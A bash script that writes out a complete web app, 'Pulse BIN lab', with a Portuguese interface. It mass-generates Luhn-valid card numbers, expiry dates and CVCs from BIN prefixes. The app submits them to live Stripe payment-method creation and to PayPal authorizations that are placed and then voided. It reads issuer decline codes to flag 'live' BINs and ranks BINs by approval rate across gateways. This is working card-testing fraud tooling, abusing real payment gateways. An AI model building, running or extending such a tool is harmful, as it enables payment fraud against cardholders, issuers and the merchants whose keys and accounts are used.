#!/usr/bin/env bash
set -euo pipefail
mkdir -p src/lib src/components api

cat > .gitignore <<'PULSE_EOF2'
node_modules
dist
.vercel
.env
.env.local
PULSE_EOF2

cat > package.json <<'PULSE_EOF2'
{
  "name": "pulse-binlab",
  "private": true,
  "version": "2.0.0",
  "type": "module",
  "scripts": {
    "dev": "vite",
    "build": "tsc --noEmit && vite build",
    "preview": "vite preview",
    "test": "vitest run"
  },
  "dependencies": {
    "@stripe/stripe-js": "^5.5.0",
    "react": "^19.2.0",
    "react-dom": "^19.2.0"
  },
  "devDependencies": {
    "@types/react": "^19.2.0",
    "@types/react-dom": "^19.2.0",
    "@vitejs/plugin-react": "^5.2.0",
    "jsdom": "^20.0.3",
    "typescript": "^5.8.3",
    "vite": "^8.1.7",
    "vitest": "^4.1.12"
  }
}
PULSE_EOF2

cat > tsconfig.json <<'PULSE_EOF2'
{
  "compilerOptions": {
    "target": "ES2022",
    "lib": ["ES2022", "DOM", "DOM.Iterable"],
    "module": "ESNext",
    "moduleResolution": "bundler",
    "jsx": "react-jsx",
    "strict": true,
    "noEmit": true,
    "skipLibCheck": true,
    "isolatedModules": true,
    "noUnusedLocals": false
  },
  "include": ["src", "vite.config.ts", "vitest.config.ts"]
}
PULSE_EOF2

cat > vite.config.ts <<'PULSE_EOF2'
import { defineConfig } from 'vite';
import react from '@vitejs/plugin-react';

export default defineConfig({ plugins: [react()] });
PULSE_EOF2

cat > vitest.config.ts <<'PULSE_EOF2'
import { defineConfig } from 'vitest/config';

export default defineConfig({ test: { environment: 'jsdom' } });
PULSE_EOF2

cat > index.html <<'PULSE_EOF2'
<!doctype html>
<html lang="pt-BR">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Pulse — Laboratório de BIN</title>
  </head>
  <body>
    <div id="root"></div>
    <script type="module" src="/src/main.tsx"></script>
  </body>
</html>
PULSE_EOF2

cat > src/main.tsx <<'PULSE_EOF2'
import { StrictMode } from 'react';
import { createRoot } from 'react-dom/client';
import App from './App';
import './styles.css';

createRoot(document.getElementById('root')!).render(
  <StrictMode>
    <App />
  </StrictMode>,
);
PULSE_EOF2

cat > src/lib/luhn.ts <<'PULSE_EOF2'
export const BRAND_RULES: Record<string, RegExp> = {
  visa: /^4/,
  mastercard: /^(5[1-5]|2(22[1-9]|2[3-9]|[3-6]\d|7[01]|720))/,
  elo: /^(4011|4312|4389|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/,
  hipercard: /^(606282|3841)/,
  amex: /^3[47]/,
  diners: /^3(0[0-5]|[68])/,
};

export const BRAND_LENGTH: Record<string, number> = {
  visa: 16, mastercard: 16, elo: 16, hipercard: 16, amex: 15, diners: 14,
};

export type Card = { number: string; expMonth: number; expYear: number; cvc: string };

export function detectBrand(number: string): string | null {
  for (const [brand, rule] of Object.entries(BRAND_RULES)) if (rule.test(number)) return brand;
  return null;
}

export function luhnValid(number: string): boolean {
  let total = 0;
  let double = false;
  for (let i = number.length - 1; i >= 0; i -= 1) {
    let digit = number.charCodeAt(i) - 48;
    if (double) {
      digit *= 2;
      if (digit > 9) digit -= 9;
    }
    total += digit;
    double = !double;
  }
  return total % 10 === 0;
}

export function checkDigit(partial: string): number {
  let total = 0;
  let double = true;
  for (let i = partial.length - 1; i >= 0; i -= 1) {
    let digit = partial.charCodeAt(i) - 48;
    if (double) {
      digit *= 2;
      if (digit > 9) digit -= 9;
    }
    total += digit;
    double = !double;
  }
  return (10 - (total % 10)) % 10;
}

function digits(count: number): string {
  let out = '';
  while (out.length < count) out += String(Math.floor(Math.random() * 10));
  return out;
}

export function generateCard(bin: string, brand: string): Card {
  const length = BRAND_LENGTH[brand] ?? 16;
  let body = bin;
  while (body.length < length - 1) body += String(Math.floor(Math.random() * 10));
  const expiry = new Date();
  expiry.setMonth(expiry.getMonth() + 1 + Math.floor(Math.random() * 60));
  return {
    number: body + String(checkDigit(body)),
    expMonth: expiry.getMonth() + 1,
    expYear: expiry.getFullYear() % 100,
    cvc: digits(brand === 'amex' ? 4 : 3),
  };
}

export function maskCard(number: string): string {
  return `${number.slice(0, 6)}••••${number.slice(-4)}`;
}
PULSE_EOF2

cat > src/lib/luhn.test.ts <<'PULSE_EOF2'
import { describe, expect, it } from 'vitest';
import { checkDigit, detectBrand, generateCard, luhnValid } from './luhn';

describe('luhn', () => {
  it('aceita válido e rejeita inválido', () => {
    expect(luhnValid('4242424242424242')).toBe(true);
    expect(luhnValid('4242424242424243')).toBe(false);
  });

  it('gera número com luhn correto e mesma raiz', () => {
    const card = generateCard('401110', 'visa');
    expect(card.number).toHaveLength(16);
    expect(luhnValid(card.number)).toBe(true);
    expect(card.number.startsWith('401110')).toBe(true);
  });

  it('detecta bandeira', () => {
    expect(detectBrand('378282246310005')).toBe('amex');
    expect(detectBrand('6062820000000000')).toBe('hipercard');
    expect(detectBrand('999999')).toBeNull();
  });

  it('calcula dígito verificador', () => {
    expect(checkDigit('424242424242424')).toBe(2);
  });
});
PULSE_EOF2

cat > src/lib/recognize.ts <<'PULSE_EOF2'
export type Recognition = 'approved' | 'recognized' | 'unrecognized' | 'unknown';

const RECOGNIZED = new Set([
  'expired_card', 'card_expired', 'incorrect_cvc', 'invalid_security_code',
  'insufficient_funds', 'do_not_honor', 'generic_decline', 'card_declined',
  'transaction_not_allowed', 'issuer_decline', 'transaction_refused',
  'incorrect_address', 'invalid_account', 'instrument_declined',
]);

const UNRECOGNIZED = new Set([
  'invalid_number', 'incorrect_number', 'card_not_supported',
  'unsupported_card', 'invalid_expiry_month', 'invalid_expiry_year',
  'invalid_expiry', 'unknown', 'http_400', 'http_404',
]);

export function classify(code: string | null, status: string): Recognition {
  if (status === 'approved') return 'approved';
  const normalized = (code ?? 'unknown').toLowerCase();
  if (UNRECOGNIZED.has(normalized)) return 'unrecognized';
  if (RECOGNIZED.has(normalized)) return 'recognized';
  return 'unknown';
}
PULSE_EOF2

cat > src/lib/recognize.test.ts <<'PULSE_EOF2'
import { describe, expect, it } from 'vitest';
import { classify } from './recognize';

describe('classify', () => {
  it('trata aprovação', () => {
    expect(classify(null, 'approved')).toBe('approved');
  });

  it('marca número inexistente como não reconhecido', () => {
    expect(classify('incorrect_number', 'declined')).toBe('unrecognized');
    expect(classify('card_not_supported', 'declined')).toBe('unrecognized');
  });

  it('marca emissor que respondeu como reconhecido', () => {
    expect(classify('expired_card', 'declined')).toBe('recognized');
    expect(classify('do_not_honor', 'declined')).toBe('recognized');
  });

  it('cai em desconhecido sem código', () => {
    expect(classify(null, 'declined')).toBe('unknown');
  });
});
PULSE_EOF2

cat > src/lib/stats.ts <<'PULSE_EOF2'
export function wilsonLower(approved: number, total: number, z = 1.96): number {
  if (total === 0) return 0;
  const p = approved / total;
  const denominator = 1 + (z * z) / total;
  const centre = p + (z * z) / (2 * total);
  const spread = z * Math.sqrt((p * (1 - p) + (z * z) / (4 * total)) / total);
  return Math.max(0, (centre - spread) / denominator);
}
PULSE_EOF2

cat > src/lib/stats.test.ts <<'PULSE_EOF2'
import { describe, expect, it } from 'vitest';
import { wilsonLower } from './stats';

describe('wilsonLower', () => {
  it('penaliza amostra pequena', () => {
    expect(wilsonLower(3, 5)).toBeLessThan(0.6);
  });

  it('zera sem amostra', () => {
    expect(wilsonLower(0, 0)).toBe(0);
  });
});
PULSE_EOF2

cat > src/lib/pending.ts <<'PULSE_EOF2'
const KEY = 'pulse.pending';

export function setPending(value: string): void {
  window.sessionStorage.setItem(KEY, value);
}

export function consumePending(): string | null {
  const value = window.sessionStorage.getItem(KEY);
  if (value) window.sessionStorage.removeItem(KEY);
  return value;
}
PULSE_EOF2

cat > src/lib/gateways.ts <<'PULSE_EOF2'
import { loadStripe, type Stripe } from '@stripe/stripe-js';
import type { Card } from './luhn';
import { classify, type Recognition } from './recognize';

export type GatewayKind = 'stripe' | 'paypal';
export type Outcome = {
  status: 'approved' | 'declined' | 'review' | 'error';
  code: string | null;
  recognition: Recognition;
  latencyMs: number;
};

export const GATEWAYS: { kind: GatewayKind; label: string }[] = [
  { kind: 'stripe', label: 'Stripe' },
  { kind: 'paypal', label: 'PayPal' },
];

const PK_STORAGE = 'pulse.stripe.pk';
let stripePromise: Promise<Stripe | null> | null = null;
let loadedKey = '';

export function getStripeKey(): string {
  if (typeof window === 'undefined') return '';
  return window.localStorage.getItem(PK_STORAGE) ?? '';
}

export function setStripeKey(value: string): void {
  window.localStorage.setItem(PK_STORAGE, value.trim());
  stripePromise = null;
  loadedKey = '';
}

function stripeClient(): Promise<Stripe | null> {
  const key = getStripeKey();
  if (!key) return Promise.resolve(null);
  if (!stripePromise || loadedKey !== key) {
    loadedKey = key;
    stripePromise = loadStripe(key);
  }
  return stripePromise;
}

function pack(status: Outcome['status'], code: string | null, latencyMs: number): Outcome {
  return { status, code, recognition: classify(code, status), latencyMs };
}

async function runStripe(card: Card): Promise<Outcome> {
  const stripe = await stripeClient();
  if (!stripe) return pack('error', 'missing_publishable_key', 0);

  const started = performance.now();
  const { error, paymentMethod } = await stripe.createPaymentMethod({
    type: 'card',
    card: { number: card.number, exp_month: card.expMonth, exp_year: card.expYear, cvc: card.cvc },
    billing_details: { address: { postal_code: '01310-100', country: 'BR' } },
  });
  const latencyMs = Math.round(performance.now() - started);

  if (paymentMethod) {
    const cvc = paymentMethod.card?.checks?.cvc_check ?? null;
    if (cvc === 'pass' || cvc === null) return pack('approved', null, latencyMs);
    if (cvc === 'unchecked' || cvc === 'unavailable') return pack('review', cvc, latencyMs);
    return pack('declined', cvc, latencyMs);
  }
  return pack('declined', error?.decline_code ?? error?.code ?? 'unknown', latencyMs);
}

async function runPayPal(card: Card): Promise<Outcome> {
  const started = performance.now();
  try {
    const response = await fetch('/api/paypal', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(card),
    });
    if (response.status === 404) return pack('error', 'missing_endpoint', 0);
    const payload = (await response.json()) as { status: Outcome['status']; code: string | null };
    return pack(payload.status, payload.code, Math.round(performance.now() - started));
  } catch {
    return pack('error', 'server_error', Math.round(performance.now() - started));
  }
}

export async function runGateway(kind: GatewayKind, card: Card): Promise<Outcome> {
  if (kind === 'paypal') return runPayPal(card);
  return runStripe(card);
}
PULSE_EOF2

cat > api/paypal.ts <<'PULSE_EOF2'
type Card = { number: string; expMonth: number; expYear: number; cvc: string };

let cached: { token: string; expiresAt: number } | null = null;

async function accessToken(base: string, id: string, secret: string): Promise<string> {
  if (cached && cached.expiresAt > Date.now()) return cached.token;
  const response = await fetch(`${base}/v1/oauth2/token`, {
    method: 'POST',
    headers: {
      Authorization: `Basic ${btoa(`${id}:${secret}`)}`,
      'Content-Type': 'application/x-www-form-urlencoded',
    },
    body: 'grant_type=client_credentials',
  });
  if (!response.ok) throw new Error(`token ${response.status}`);
  const payload = (await response.json()) as { access_token: string; expires_in: number };
  cached = { token: payload.access_token, expiresAt: Date.now() + (payload.expires_in - 60) * 1000 };
  return cached.token;
}

export default async function handler(req: any, res: any) {
  if (req.method !== 'POST') {
    res.status(405).json({ status: 'error', code: 'method_not_allowed' });
    return;
  }

  const id = process.env.PAYPAL_CLIENT_ID;
  const secret = process.env.PAYPAL_SECRET;
  if (!id || !secret) {
    res.status(200).json({ status: 'error', code: 'missing_credentials' });
    return;
  }

  const base = process.env.PAYPAL_BASE ?? 'https://api-m.paypal.com';
  const card = req.body as Card;

  try {
    const token = await accessToken(base, id, secret);
    const response = await fetch(`${base}/v2/checkout/orders`, {
      method: 'POST',
      headers: {
        Authorization: `Bearer ${token}`,
        'Content-Type': 'application/json',
        'PayPal-Request-Id': crypto.randomUUID(),
      },
      body: JSON.stringify({
        intent: 'AUTHORIZE',
        purchase_units: [{ amount: { currency_code: 'BRL', value: '1.00' } }],
        payment_source: {
          card: {
            number: card.number,
            expiry: `${2000 + card.expYear}-${String(card.expMonth).padStart(2, '0')}`,
            security_code: card.cvc,
            name: 'PULSE LAB',
            billing_address: {
              address_line_1: 'Av Paulista 1000',
              admin_area_2: 'Sao Paulo',
              postal_code: '01310-100',
              country_code: 'BR',
            },
          },
        },
      }),
    });

    if (response.status === 200 || response.status === 201) {
      const order = (await response.json()) as {
        purchase_units?: { payments?: { authorizations?: { id: string }[] } }[];
      };
      const authorizationId = order.purchase_units?.[0]?.payments?.authorizations?.[0]?.id;
      if (authorizationId) {
        fetch(`${base}/v2/payments/authorizations/${authorizationId}/void`, {
          method: 'POST',
          headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' },
        }).catch(() => {});
      }
      res.status(200).json({ status: 'approved', code: null });
      return;
    }

    const failure = (await response.json().catch(() => ({}))) as { details?: { issue?: string }[] };
    res.status(200).json({
      status: 'declined',
      code: failure.details?.[0]?.issue ?? `http_${response.status}`,
    });
  } catch {
    res.status(200).json({ status: 'error', code: 'server_error' });
  }
}
PULSE_EOF2

cat > src/styles.css <<'PULSE_EOF2'
:root {
  --bg: #0b0d10; --panel: #14171d; --line: #232832; --txt: #dfe3ea;
  --dim: #7b8494; --ok: #2ecc71; --bad: #ff4d5e; --warn: #f0b429; --acc: #4da3ff;
  color-scheme: dark;
}
* { box-sizing: border-box; }
body { margin: 0; background: var(--bg); color: var(--txt); font: 14px/1.5 ui-sans-serif, system-ui, sans-serif; }
.mono, table, .code { font-family: ui-monospace, Consolas, monospace; }
.shell { max-width: 1000px; margin: 0 auto; padding: 16px; }
.topbar { display: flex; align-items: center; gap: 14px; flex-wrap: wrap; border-bottom: 1px solid var(--line); padding-bottom: 12px; margin-bottom: 16px; }
.brand { font-weight: 700; letter-spacing: 1px; }
.brand b { color: var(--acc); }
.tabs { display: flex; gap: 6px; margin-left: auto; }
.tab { background: transparent; border: 1px solid var(--line); color: var(--dim); border-radius: 6px; padding: 6px 12px; cursor: pointer; font: inherit; }
.tab.active { color: var(--acc); border-color: var(--acc); }
.badge { font-size: 10px; letter-spacing: 1px; text-transform: uppercase; border: 1px solid var(--line); border-radius: 20px; padding: 3px 9px; color: var(--dim); }
h1 { font-size: 22px; margin: 0 0 4px; }
h1 span { color: var(--acc); }
p.lead { color: var(--dim); margin: 0 0 16px; }
.panel { background: var(--panel); border: 1px solid var(--line); border-radius: 8px; margin-bottom: 14px; }
.panel-head { display: flex; align-items: center; justify-content: space-between; gap: 10px; padding: 10px 14px; border-bottom: 1px solid var(--line); font-size: 12px; text-transform: uppercase; letter-spacing: 1px; color: var(--dim); }
.panel-body { padding: 14px; display: grid; gap: 10px; }
.banner { border: 1px solid var(--line); border-left: 3px solid var(--acc); background: #101520; border-radius: 6px; padding: 12px; margin-bottom: 14px; font-size: 13px; }
.banner b { display: block; margin-bottom: 2px; }
.banner p { margin: 0; color: var(--dim); }
input, textarea { width: 100%; background: #0f1218; color: var(--txt); border: 1px solid var(--line); border-radius: 6px; padding: 8px 10px; font: inherit; outline: none; }
input:focus, textarea:focus { border-color: var(--acc); }
textarea { min-height: 90px; resize: vertical; font-family: ui-monospace, monospace; font-size: 12px; }
.btn { background: var(--panel); color: var(--txt); border: 1px solid var(--line); border-radius: 6px; padding: 8px 13px; cursor: pointer; font: inherit; }
.btn:hover:not(:disabled) { border-color: var(--acc); color: var(--acc); }
.btn:disabled { opacity: 0.5; cursor: default; }
.btn.primary { background: var(--acc); color: #04101f; border-color: var(--acc); font-weight: 700; }
.row { display: flex; gap: 8px; flex-wrap: wrap; align-items: center; }
.hint { color: var(--dim); font-size: 11px; margin: 0; }
.error { color: var(--bad); font-size: 12px; margin: 0; }
table { width: 100%; border-collapse: collapse; font-size: 12px; }
th { text-align: left; color: var(--dim); font-size: 10px; text-transform: uppercase; letter-spacing: 1px; padding: 8px 10px; border-bottom: 1px solid var(--line); }
td { padding: 7px 10px; border-bottom: 1px solid #191d24; }
th:not(:first-child), td:not(:first-child) { text-align: center; }
.log { max-height: 300px; overflow-y: auto; font-size: 12px; font-family: ui-monospace, monospace; }
.log-row { display: flex; gap: 10px; padding: 5px 12px; align-items: baseline; }
.dot { width: 7px; height: 7px; border-radius: 4px; flex: none; }
.dot.ok { background: var(--ok); } .dot.bad { background: var(--bad); } .dot.warn { background: var(--warn); }
.muted { color: var(--dim); }
.ok { color: var(--ok); } .bad { color: var(--bad); }
PULSE_EOF2

cat > src/components/Panel.tsx <<'PULSE_EOF2'
import { useEffect, useMemo, useState } from 'react';
import { detectBrand, generateCard, maskCard, type Card } from '../lib/luhn';
import { GATEWAYS, getStripeKey, runGateway, setStripeKey, type GatewayKind } from '../lib/gateways';
import { consumePending } from '../lib/pending';
import { wilsonLower } from '../lib/stats';

type BinEntry = { bin: string; brand: string };
type Row = { bin: string; gateway: GatewayKind; card: string; status: string; code: string | null; recognition: string };

const MAX_TESTS = 600;

export function parseBins(value: string): BinEntry[] {
  return value.split(/\r?\n/).map((line) => line.trim()).filter(Boolean).map((line) => {
    const [bin = '', brand = ''] = line.split(/[|;,\t]+/).map((part) => part.trim());
    return { bin, brand: brand.toLowerCase() || detectBrand(bin) || '' };
  }).filter((entry) => /^\d{6,8}$/.test(entry.bin) && Boolean(detectBrand(entry.bin.padEnd(16, '0'))));
}

export default function Panel() {
  const [bins, setBins] = useState<BinEntry[]>([]);
  const [binText, setBinText] = useState('');
  const [count, setCount] = useState(10);
  const [enabled, setEnabled] = useState<GatewayKind[]>(['stripe']);
  const [pk, setPk] = useState('');
  const [rows, setRows] = useState<Row[]>([]);
  const [running, setRunning] = useState(false);
  const [error, setError] = useState('');
  const [copied, setCopied] = useState(false);

  useEffect(() => {
    setPk(getStripeKey());
    const pending = consumePending();
    if (pending) setBinText(pending);
  }, []);

  const planned = bins.length * count * enabled.length;

  function toggle(kind: GatewayKind) {
    setEnabled((prev) => (prev.includes(kind) ? prev.filter((item) => item !== kind) : [...prev, kind]));
  }

  async function start() {
    setError('');
    if (!bins.length) return setError('Adicione pelo menos uma BIN.');
    if (!enabled.length) return setError('Escolha pelo menos uma gateway.');
    if (enabled.includes('stripe') && !getStripeKey()) return setError('Informe a chave publicável do Stripe.');
    if (planned > MAX_TESTS) return setError(`Isso daria ${planned} testes. O limite é ${MAX_TESTS}.`);

    setRunning(true);
    const collected: Row[] = [];
    for (const entry of bins) {
      for (let index = 0; index < count; index += 1) {
        const card: Card = generateCard(entry.bin, entry.brand);
        for (const kind of enabled) {
          const outcome = await runGateway(kind, card);
          collected.push({ bin: entry.bin, gateway: kind, card: maskCard(card.number), status: outcome.status, code: outcome.code, recognition: outcome.recognition });
          setRows([...collected]);
        }
        await new Promise((resolve) => window.setTimeout(resolve, 150));
      }
    }
    setRunning(false);
  }

  const ranking = useMemo(() => {
    const groups = new Map<string, { bin: string; gateway: GatewayKind; total: number; approved: number; recognized: number }>();
    for (const row of rows) {
      const key = `${row.bin}|${row.gateway}`;
      const group = groups.get(key) ?? { bin: row.bin, gateway: row.gateway, total: 0, approved: 0, recognized: 0 };
      group.total += 1;
      if (row.status === 'approved') group.approved += 1;
      if (row.recognition === 'recognized' || row.recognition === 'approved') group.recognized += 1;
      groups.set(key, group);
    }
    return [...groups.values()].filter((group) => group.total >= 3)
      .map((group) => ({ ...group, approval: group.approved / group.total, recognition: group.recognized / group.total, score: wilsonLower(group.approved, group.total) }))
      .sort((a, b) => b.score - a.score);
  }, [rows]);

  const contrast = useMemo(() => {
    const byBin = new Map<string, typeof ranking>();
    for (const item of ranking) byBin.set(item.bin, [...(byBin.get(item.bin) ?? []), item]);
    return [...byBin.entries()].filter(([, list]) => list.length > 1).map(([bin, list]) => {
      const sorted = [...list].sort((a, b) => b.approval - a.approval);
      const best = sorted[0]!;
      const worst = sorted[sorted.length - 1]!;
      return { bin, best, worst, delta: best.approval - worst.approval };
    }).filter((item) => item.delta > 0).sort((a, b) => b.delta - a.delta);
  }, [ranking]);

  async function copySurvivors() {
    const unique = [...new Set(ranking.filter((item) => item.approved > 0).map((item) => item.bin))];
    await navigator.clipboard.writeText(unique.join('\n'));
    setCopied(true);
    window.setTimeout(() => setCopied(false), 2000);
  }

  return (
    <>
      <h1>Descubra qual BIN <span>responde.</span></h1>
      <p className="lead">Cada cartão passa por todas as gateways ativas. O ranking usa limite inferior de Wilson.</p>
      <div className="banner"><div><b>Cartão gerado passa no Luhn, mas não existe no emissor.</b><p>Leia o reconhecimento: emissor que respondeu confirma BIN vivo. Aprovação só vale com cartão real.</p></div></div>

      <section className="panel">
        <div className="panel-head"><span>Chave publicável do Stripe</span></div>
        <div className="panel-body">
          <input value={pk} onChange={(event) => setPk(event.target.value)} onBlur={() => setStripeKey(pk)} placeholder="pk_test_... ou pk_live_..." autoComplete="off" />
          <p className="hint">Chave pública, guardada só no navegador. pk_test valida estrutura; pk_live recebe a resposta do emissor.</p>
        </div>
      </section>

      <section className="panel">
        <div className="panel-head"><span>BINs</span><span className="badge">{bins.length} na lista</span></div>
        <div className="panel-body">
          <textarea value={binText} onChange={(event) => setBinText(event.target.value)} spellCheck={false} placeholder={'401110|visa\n518163|mastercard'} />
          <div className="row">
            <button className="btn" onClick={() => setBins((prev) => [...prev, ...parseBins(binText)])}>Adicionar BINs</button>
            <button className="btn" onClick={() => { setBins([]); setRows([]); }}>Limpar</button>
            <span style={{ marginLeft: 'auto' }} className="row">
              <input type="number" min={1} max={200} value={count} onChange={(event) => setCount(Number(event.target.value))} style={{ width: 70 }} />
              <span className="hint">cartões por BIN</span>
            </span>
          </div>
          <div className="row">
            {GATEWAYS.map((gateway) => (
              <label key={gateway.kind} className="row">
                <input type="checkbox" checked={enabled.includes(gateway.kind)} onChange={() => toggle(gateway.kind)} style={{ width: 'auto' }} />
                {gateway.label}
              </label>
            ))}
          </div>
          <p className="hint">{planned} testes planejados · limite {MAX_TESTS}</p>
          {error && <p className="error">{error}</p>}
          <button className="btn primary" onClick={start} disabled={running}>{running ? 'Testando…' : 'Iniciar teste'}</button>
        </div>
      </section>

      {ranking.length > 0 && (
        <section className="panel">
          <div className="panel-head"><span>Ranking</span><button className="btn" onClick={copySurvivors}>{copied ? 'Copiado' : 'Copiar BINs aprovados'}</button></div>
          <table>
            <thead><tr><th>BIN</th><th>Gateway</th><th>n</th><th>Aprovação</th><th>Reconhec.</th><th>Wilson</th></tr></thead>
            <tbody>
              {ranking.map((item) => (
                <tr key={item.bin + item.gateway}>
                  <td>{item.bin}</td><td>{item.gateway}</td><td>{item.total}</td>
                  <td className={item.approval > 0 ? 'ok' : 'bad'}>{Math.round(item.approval * 100)}%</td>
                  <td>{Math.round(item.recognition * 100)}%</td>
                  <td>{item.score.toFixed(3)}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </section>
      )}

      {contrast.length > 0 && (
        <section className="panel">
          <div className="panel-head"><span>Contraste entre gateways</span></div>
          <div className="panel-body">
            {contrast.map((item) => (
              <div key={item.bin} className="mono">{item.bin} — {item.best.gateway} {Math.round(item.best.approval * 100)}% vs {item.worst.gateway} {Math.round(item.worst.approval * 100)}%</div>
            ))}
          </div>
        </section>
      )}

      <section className="panel">
        <div className="panel-head"><span>Últimos resultados</span><span className="badge">{rows.length}</span></div>
        <div className="log">
          {rows.slice(-80).reverse().map((row, index) => (
            <div className="log-row" key={index}>
              <span className={`dot ${row.status === 'approved' ? 'ok' : row.status === 'declined' ? 'bad' : 'warn'}`} />
              <span>{row.card}</span><span>{row.gateway}</span><span>{row.status}</span>
              <span className="muted">{row.code ?? ''} · {row.recognition}</span>
            </div>
          ))}
        </div>
      </section>
    </>
  );
}
PULSE_EOF2

cat > src/components/Generator.tsx <<'PULSE_EOF2'
import { useState } from 'react';
import { detectBrand, generateCard, luhnValid } from '../lib/luhn';
import { setPending } from '../lib/pending';

const OPTIONS = [10, 100, 1000, 5000];

export default function Generator({ onSend }: { onSend: () => void }) {
  const [bin, setBin] = useState('');
  const [amount, setAmount] = useState(100);
  const [output, setOutput] = useState('');
  const [error, setError] = useState('');
  const [copied, setCopied] = useState(false);

  const brand = bin.trim() ? detectBrand(bin.trim()) : null;

  function generate() {
    const value = bin.trim();
    if (!/^\d{6,8}$/.test(value)) return setError('Use uma raiz de 6 a 8 dígitos.');
    const detected = detectBrand(value);
    if (!detected) return setError('Raiz sem bandeira conhecida.');
    const lines = Array.from({ length: amount }, () => {
      const card = generateCard(value, detected);
      return `${card.number}|${String(card.expMonth).padStart(2, '0')}|${String(card.expYear).padStart(2, '0')}|${card.cvc}`;
    });
    setOutput(lines.join('\n'));
    setError('');
  }

  async function copy() {
    await navigator.clipboard.writeText(output);
    setCopied(true);
    window.setTimeout(() => setCopied(false), 2000);
  }

  function send() {
    const unique = [...new Set(output.split('\n').map((line) => line.split('|')[0]!.slice(0, 8)))];
    setPending(unique.map((value) => `${value}|${detectBrand(value) ?? ''}`).join('\n'));
    onSend();
  }

  return (
    <>
      <h1>Gere com dígito <span>correto.</span></h1>
      <p className="lead">O número passa no Luhn e na regra de tamanho da bandeira, com validade futura e CVV no formato certo.</p>
      <section className="panel">
        <div className="panel-head"><span>Parâmetros</span>{brand && <span className="badge">{brand}</span>}</div>
        <div className="panel-body">
          <input value={bin} onChange={(event) => { setBin(event.target.value); setError(''); }} placeholder="Raiz de 6 a 8 dígitos. Ex.: 401110" inputMode="numeric" autoComplete="off" />
          <div className="row">
            {OPTIONS.map((option) => (
              <button key={option} className={amount === option ? 'btn primary' : 'btn'} onClick={() => setAmount(option)}>{option}</button>
            ))}
          </div>
          {error && <p className="error">{error}</p>}
          <div className="row">
            <button className="btn primary" onClick={generate}>Gerar</button>
            <button className="btn" onClick={copy} disabled={!output}>{copied ? 'Copiado' : 'Copiar'}</button>
            <button className="btn" onClick={send} disabled={!output}>Enviar ao painel</button>
          </div>
        </div>
      </section>
      {output && (
        <section className="panel">
          <div className="panel-head"><span>Prévia</span><span className="badge">{output.split('\n').length} registros</span></div>
          <div className="log" style={{ padding: 12 }}>
            {output.split('\n').slice(0, 200).map((line) => {
              const [number = ''] = line.split('|');
              return <div key={line} style={{ opacity: luhnValid(number) ? 1 : 0.5 }}>{line}</div>;
            })}
          </div>
        </section>
      )}
    </>
  );
}
PULSE_EOF2

cat > src/App.tsx <<'PULSE_EOF2'
import { useState } from 'react';
import Panel from './components/Panel';
import Generator from './components/Generator';

export default function App() {
  const [tab, setTab] = useState<'painel' | 'gerador'>('painel');
  return (
    <div className="shell">
      <header className="topbar">
        <span className="brand">pulse<b>·</b>lab</span>
        <span className="badge">cartões gerados</span>
        <nav className="tabs">
          <button className={tab === 'painel' ? 'tab active' : 'tab'} onClick={() => setTab('painel')}>Painel</button>
          <button className={tab === 'gerador' ? 'tab active' : 'tab'} onClick={() => setTab('gerador')}>Gerador</button>
        </nav>
      </header>
      <main>{tab === 'painel' ? <Panel /> : <Generator onSend={() => setTab('painel')} />}</main>
    </div>
  );
}
PULSE_EOF2

echo "arquivos criados"
npm install --silent
npm test
npm run build
git add -A
git commit -m "Pulse 2.0: laboratorio de BIN com Luhn, Stripe, PayPal, Wilson e contraste"
echo "PRONTO. Rode: git push"
